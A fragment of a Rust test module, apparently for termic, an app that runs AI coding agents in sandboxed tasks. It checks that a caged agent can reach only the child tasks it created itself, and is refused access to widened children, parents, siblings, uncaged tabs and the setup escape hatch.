        // unanswered prompt grants nothing.
        let _ = caged_as("no-grant", with("setup_uncaged", |c| if let Command::New { project, prompt, .. } = c {
            *project = Some("api".into());
            *prompt = Some(r#"{"setupUncaged":true}"#.into());
        }), &h);
        for id in ["kid", "no-grant"] {
            assert!(!crate::uncaged_setup_granted(id), "{id}");
        }
        let methods: std::collections::BTreeSet<String> = h.rpc_calls.lock().unwrap().iter().map(|(m, _)| m.clone()).collect();
        assert!(!methods.contains("run_script"), "no caged verb reaches the setup launcher: {methods:?}");
        // the escape hatch is a Tauri command; the CLI's crates never name it,
        // and in this file only the answered prompt grants.
        let hatch = concat!("setup_rerun", "_uncaged");
        let src = include_str!("cli_server.rs");
        let live = &src[..src.find("#[cfg(test)]\npub(crate) mod test_support").unwrap()];
        assert!(!live.contains(hatch));
        for other in [include_str!("../../termic-cli/src/lib.rs"), include_str!("../../termic-proto/src/lib.rs")] {
            assert!(!other.contains(hatch) && !other.contains("grant_uncaged_setup"));
        }
        assert_eq!(live.matches("grant_uncaged_setup(").count(), 1, "one grant site, behind the prompt's answer");
        assert!(live.contains("SetupRun::NeedsPerson if setup_uncaged => {\n                    crate::grant_uncaged_setup(tid, c.setup"));
        assert_eq!(include_str!("lib.rs").matches("grant_uncaged_setup(&").count(), 1, "lib.rs grants only in the Tauri command");
    }

    // ── phase 2: status / wait / result / logs / send on own children ──

    /// `c1` (whose own parent is `w3`) created `kid`, which created
    /// `grandkid`; `sibling` hangs off `w3` too; `elsewhere` sits in another
    /// profile and claims `c1` as its creator. `kid` has an agent tab, a
    /// shell tab and a run tab, a transcript and some output.
    fn family() -> (StubHost, tempfile::TempDir) {
        let mut h = host();
        // what `child_for` forces: the creator's cage, Keychain block and role.
        let caged = |id: &str, name: &str, by: &str| Task {
            sandbox_mode: Some(SandboxMode::Enforce),
            sandbox_enabled: true,
            sandbox_block_keychain: true,
            role: Some("gh-push".into()),
            created_by: Some(CreatedBy { task_id: by.into(), floor: Some(SandboxMode::Enforce) }),
            ..task(id, name, "p1", &format!("/tasks/web/{name}"))
        };
        h.tasks.last_mut().unwrap().created_by = Some(CreatedBy { task_id: "w3".into(), floor: Some(SandboxMode::Enforce) });
        h.tasks.push(caged("k1", "kid", "c1"));
        h.tasks.push(caged("g1", "grandkid", "k1"));
        h.tasks.push(caged("s1", "sibling", "w3"));
        h.tasks.push(Task {
            profile: ProfileId::Slug("work".into()),
            ..caged("o1", "elsewhere", "c1")
        });
        h.tasks.iter_mut().find(|t| t.id == "o1").unwrap().project_id = "p9".into();

        let tab = |id: &str, kind: &str, cli: &str, default: bool| TabAgentState {
            props: Default::default(),
            delegated: None,
            working_since: None,
            id: id.into(),
            kind: kind.into(),
            cli: cli.into(),
            title: id.into(),
            state: (kind == "agent").then(|| "done".into()),
            queued: 0,
            capable: kind == "agent",
            live: true,
            is_default: default,
        };
        let state = |tabs: Vec<TabAgentState>| TaskAgentState { usage: None,
            props: Default::default(),
            state: "done".into(),
            tabs: tabs.len() as u32,
            queued: 0,
            capable: true,
            tab_states: tabs,
            pane_tab_states: vec![],
            hydrated: true,
        };
        let mut states: Vec<(&str, TaskAgentState)> = vec![(
            "k1",
            state(vec![tab("t-agent", "agent", "claude", true), tab("t-sh", "shell", "shell", false), tab("t-run", "run", "shell", false)]),
        )];
        for other in ["g1", "s1", "o1", "w3", "w1", "c1"] {
            states.push((other, state(vec![tab("t-agent", "agent", "claude", true)])));
        }
        h.push_states(&states);
        for (t, kind, pty) in [("k1", "agent", "pty-k1"), ("k1", "aux", "pty-aux")] {
            h.role_ptys.lock().unwrap().insert((t.into(), kind.into()), pty.into());
        }
        for (tab, pty) in [("t-agent", "pty-k1"), ("t-sh", "pty-sh"), ("t-run", "pty-run")] {
            h.tab_ptys.lock().unwrap().insert(("k1".into(), tab.into()), pty.into());
        }
        for pty in ["pty-k1", "pty-aux", "pty-sh", "pty-run"] {
            h.pty_rings.lock().unwrap().insert(pty.into(), (format!("out of {pty}").into_bytes(), false));
        }
        let home = tempfile::tempdir().unwrap();
        let dir = home.path().join(".claude/projects").join(claude_project_dir_name("/tasks/web/kid"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("s.jsonl"),
            r#"{"type":"assistant","message":{"content":[{"type":"text","text":"kid is done"}]}}"#,
        )
        .unwrap();
        h.home = Some(home.path().to_path_buf());
        h.script_rpc("send_prompt", Ok(serde_json::json!({ "mode": "delivered", "capable": true })));
        (h, home)
    }

    fn phase2(target: &str) -> Vec<Command> {
        [
            serde_json::json!({ "cmd": "status", "task": target }),
            serde_json::json!({ "cmd": "wait", "task": target, "timeout_ms": 50 }),
            serde_json::json!({ "cmd": "result", "task": target }),
            serde_json::json!({ "cmd": "logs", "task": target }),
            serde_json::json!({ "cmd": "send", "task": target, "prompt": "hi" }),
        ]
        .into_iter()
        .map(|v| serde_json::from_value(v).unwrap())
        .collect()
    }

    fn sent_prompts(h: &StubHost) -> Vec<serde_json::Value> {
        h.rpc_calls.lock().unwrap().iter().filter(|(m, _)| m == "send_prompt").map(|(_, p)| p.clone()).collect()
    }

    #[test]
    fn phase2_verbs_reach_an_own_child() {
        if !crate::sandbox::available() { return; }
        let (h, _home) = family();
        for target in ["kid", "k1", "web/kid"] {
            for cmd in phase2(target) {
                let r = caged(cmd.clone(), &h);
                assert!(r.ok, "{target} {cmd:?}: {r:?}");
            }
        }
        let Some(ReplyData::Logs(l)) = caged(phase2("kid").remove(3), &h).data else { panic!() };
        assert_eq!((l.task_id.as_str(), l.data.as_str(), l.source.as_str()), ("k1", "out of pty-k1", "agent"));
        let Some(ReplyData::LastResult(r)) = caged(phase2("kid").remove(2), &h).data else { panic!() };
        assert_eq!(r.text, "kid is done");
        let p = &sent_prompts(&h)[0];
        assert_eq!((p["taskId"].as_str(), p["resume"].as_bool(), p["fresh"].as_bool()), (Some("k1"), Some(false), Some(false)));
        // `--tab` on an agent tab is fine for every verb that takes one.
        for raw in [
            r#"{"cmd":"logs","task":"kid","tab":"t-agent"}"#,
            r#"{"cmd":"wait","task":"kid","tab":"1","timeout_ms":50}"#,
            r#"{"cmd":"send","task":"kid","prompt":"hi","tab":"t-agent"}"#,
        ] {
            let r = caged(serde_json::from_str(raw).unwrap(), &h);
            assert!(r.ok, "{raw}: {r:?}");
        }
    }

    #[test]
    fn archive_reaches_an_own_child_only_when_the_profile_opts_in() {
        if !crate::sandbox::available() { return; }
        let (mut h, _home) = family();
        let archive = |t: &str| serde_json::from_value::<Command>(serde_json::json!({ "cmd": "archive", "task": t })).unwrap();
        let calls = |h: &StubHost| h.rpc_calls.lock().unwrap().iter().filter(|(m, _)| m == "archive_task").map(|(_, p)| p.clone()).collect::<Vec<_>>();
        // off (the default): refused before any lookup, naming the setting.
        let (code, msg) = err(&caged(archive("kid"), &h));
        assert_eq!(code, ErrorCode::Unsupported);
        assert!(msg.contains("Archive tasks they created"), "{msg}");
        assert!(calls(&h).is_empty());
        // on: its own child goes, scripts skipped, the branch kept (no deleteBranch).
        h.caged.archive = true;
        h.script_rpc("archive_task", Ok(serde_json::Value::Null));
        let r = caged(archive("kid"), &h);
        assert!(r.ok, "{r:?}");
        assert_eq!(calls(&h), vec![serde_json::json!({ "taskId": "k1", "skipScripts": true })]);
        // anything it did not create stays a typo's NotFound, and the
        // task that started it gets its own refusal.
        for other in ["sibling", "w1", "grandkid", "elsewhere", "nosuch"] {
            assert_eq!(err(&caged(archive(other), &h)).0, ErrorCode::NotFound, "{other}");
        }
        assert_eq!(err(&caged(archive("solo"), &h)).0, ErrorCode::Unsupported);
        assert_eq!(calls(&h).len(), 1, "nothing else was archived");
    }

    #[test]
    fn phase2_verbs_on_anything_else_are_not_found_like_a_typo() {
        if !crate::sandbox::available() { return; }
        let (h, _home) = family();
        // the sibling, the parent, an unrelated task, a grandchild, and a
        // task in another profile that names c1 as creator: by name, by id,
        // qualified, and with --project.
        // the caller itself and its own parent get their own refusal (below).
        for target in [
            "sibling", "s1", "fix-auth", "w1", "grandkid", "g1", "elsewhere", "o1", "ops/elsewhere", "nosuch",
        ] {
            for cmd in phase2(target) {
                assert_eq!(
                    err(&caged(cmd.clone(), &h)),
                    (ErrorCode::NotFound, format!("no task named \"{target}\" among the tasks this agent created (a sandboxed agent reaches only those)")),
                    "{cmd:?}"
                );
            }
        }
        let mut in_ops = phase2("elsewhere");
        if let Command::Status { project, .. } = &mut in_ops[0] {
            *project = Some("ops".into());
        }
        assert_eq!(err(&caged(in_ops.remove(0), &h)), (ErrorCode::NotFound, "no project named \"ops\"".into()));
        // no name means no cwd guess: the caller's own worktree is not a child.
        let cwd: Command = serde_json::from_value(serde_json::json!({ "cmd": "status", "cwd": "/tasks/web/kid" })).unwrap();
        assert_eq!(err(&caged(cwd, &h)).0, ErrorCode::BadRequest);
        assert!(h.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
    }

    #[test]
    fn naming_its_own_parent_or_itself_says_so_instead_of_not_found() {
        if !crate::sandbox::available() { return; }
        let (h, _home) = family();
        // "report back to me": the parent's id is in the caller's own record,
        // so the refusal names what happened rather than faking a typo.
        for target in ["solo", "w3"] {
            for cmd in phase2(target) {
                let (code, msg) = err(&caged(cmd.clone(), &h));
                assert_eq!(code, ErrorCode::Unsupported, "{cmd:?}");
                assert!(msg.contains("cannot reach the task that started it") && msg.contains("termic result caller"), "{msg}");
            }
        }
        for target in ["caller", "c1"] {
            let (code, msg) = err(&caged(phase2(target).remove(0), &h));
            assert_eq!(code, ErrorCode::Unsupported);
            assert!(msg.contains("not its own task"), "{msg}");
        }
        assert!(h.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
    }

    #[test]
    fn a_widened_child_is_out_of_reach_for_every_verb() {
        if !crate::sandbox::available() { return; }
        let (mut h, _home) = family();
        // a person widened kid to Off: `human_cage_edit` cleared the floor.
        let kid = h.tasks.iter_mut().find(|t| t.id == "k1").unwrap();
        kid.sandbox_mode = Some(SandboxMode::Off);
        kid.sandbox_enabled = false;
        kid.created_by.as_mut().unwrap().floor = None;
        let cmds = phase2("kid");
        // status and wait too: they show the child's tabs and state.
        for cmd in &cmds {
            let (code, msg) = err(&caged(cmd.clone(), &h));
            assert_eq!(code, ErrorCode::Unsupported, "{cmd:?}");
            assert!(msg.contains("looser"), "{cmd:?}: {msg}");
        }
        assert!(sent_prompts(&h).is_empty());

        // the same once the caller is tighter than the child, floor or not.
        let (mut h, _home) = family();
        h.tasks.iter_mut().find(|t| t.id == "k1").unwrap().sandbox_mode = Some(SandboxMode::EnforceFs);
        h.tasks.iter_mut().find(|t| t.id == "k1").unwrap().created_by.as_mut().unwrap().floor = Some(SandboxMode::EnforceFs);
        for cmd in &cmds {
            assert!(err(&caged(cmd.clone(), &h)).1.contains("looser"), "{cmd:?}");
        }
        // kid's lists allow a host the caller's do not.
        let (mut h, _home) = family();
        h.tasks.iter_mut().find(|t| t.id == "k1").unwrap().sandbox_allowed_hosts = vec!["internal\\.acme\\.com".into()];
        for cmd in &cmds {
            assert!(err(&caged(cmd.clone(), &h)).1.contains("what its project allows"), "{cmd:?}");
        }
        // a person unblocked kid's Keychain and left its mode alone.
        let (mut h, _home) = family();
        h.tasks.iter_mut().find(|t| t.id == "k1").unwrap().sandbox_block_keychain = false;
        for cmd in &cmds {
            assert!(err(&caged(cmd.clone(), &h)).1.contains("looser"), "{cmd:?}");
        }
        assert!(sent_prompts(&h).is_empty());
        // and a caller moved out of its cage has no verbs left at all.
        let (mut h, _home) = family();
        h.tasks.iter_mut().find(|t| t.id == "c1").unwrap().sandbox_mode = Some(SandboxMode::Monitor);
        for cmd in phase2("kid") {
            assert!(err(&caged(cmd, &h)).1.contains("no longer in an enforcing sandbox"));
        }
    }

    #[test]
    fn a_multi_repo_create_without_members_reports_the_host_setup() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().to_string_lossy().to_string();
        let proj = Project {
            project_type: crate::ProjectType::Multi,
            setup_script: "./host-setup.sh".into(),
            members: vec![crate::ProjectMember {
                name: "api".into(),
                root_path: root.clone(),
                setup_script: "./api-setup.sh".into(),
                ..Default::default()
            }],
            ..project("m1", "mono", &root)
        };
        // the webview runs the host's script in a setup tab for this one.
        assert_eq!(setup_scripts_for(&proj, &[]), vec![("mono".to_string(), "./host-setup.sh".to_string())]);
        assert_eq!(setup_scripts_for(&proj, &["api".into()]), vec![("api".to_string(), "./api-setup.sh".to_string())]);
    }

    #[test]
    fn switching_to_isolated_closes_every_verb_for_a_running_agent() {
        if !crate::sandbox::available() { return; }
        let (mut h, _home) = family();
        h.caged.boundary = TrustBoundary::Isolated;
        let mut cmds = phase2("kid");
        cmds.push(new_cmd("kid2"));
        cmds.push(serde_json::from_value(serde_json::json!({ "cmd": "agents" })).unwrap());
        for cmd in cmds {
            let (code, msg) = err(&caged(cmd.clone(), &h));
            assert_eq!(code, ErrorCode::Unsupported, "{cmd:?}");
            assert!(msg.contains("off in this profile"), "{cmd:?}: {msg}");
        }
        assert!(h.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
        // hello still answers, so the CLI can say what it is talking to.
        assert!(caged(Command::Hello, &h).ok);
    }

    #[test]
    fn no_phase2_verb_reaches_a_spawn_or_an_uncaged_tab() {
        if !crate::sandbox::available() { return; }
        let (h, _home) = family();
        for raw in [
            r#"{"cmd":"send","task":"kid","prompt":"hi","resume":true}"#,
            r#"{"cmd":"send","task":"kid","prompt":"hi","fresh":true}"#,
            r#"{"cmd":"logs","task":"kid","shell":true}"#,
        ] {
            let (code, msg) = err(&caged(serde_json::from_str(raw).unwrap(), &h));
            assert_eq!(code, ErrorCode::Unsupported, "{raw}");
            assert!(msg.contains("sandboxed agent"), "{raw}: {msg}");
        }
        // shell and run tabs, by id and by strip index, for every verb with --tab.
        for sel in ["t-sh", "t-run", "2", "3"] {
            for verb in [
                serde_json::json!({ "cmd": "logs", "task": "kid", "tab": sel }),
                serde_json::json!({ "cmd": "wait", "task": "kid", "tab": sel, "timeout_ms": 50 }),
                serde_json::json!({ "cmd": "send", "task": "kid", "prompt": "hi", "tab": sel }),
            ] {
                let r = caged(serde_json::from_value(verb.clone()).unwrap(), &h);
                assert_eq!(err(&r).0, ErrorCode::Unsupported, "{verb}");
            }
        }
        // a send names no tab preference the webview could follow elsewhere.
        let claims: Command = serde_json::from_value(
            serde_json::json!({ "cmd": "send", "task": "kid", "prompt": "hi", "caller_task": "w3" }),
        )
        .unwrap();
        assert!(caged(claims, &h).ok);
        for p in sent_prompts(&h) {
            assert_eq!((p["resume"].as_bool(), p["fresh"].as_bool()), (Some(false), Some(false)), "{p}");
            assert!(p["preferredTabId"].is_null(), "{p}");
        }
        let methods: std::collections::BTreeSet<String> =
            h.rpc_calls.lock().unwrap().iter().map(|(m, _)| m.clone()).collect();
        assert_eq!(methods, ["send_prompt".to_string()].into(), "no create, tab or script rpc");
    }

    use std::io::Write as _;
}
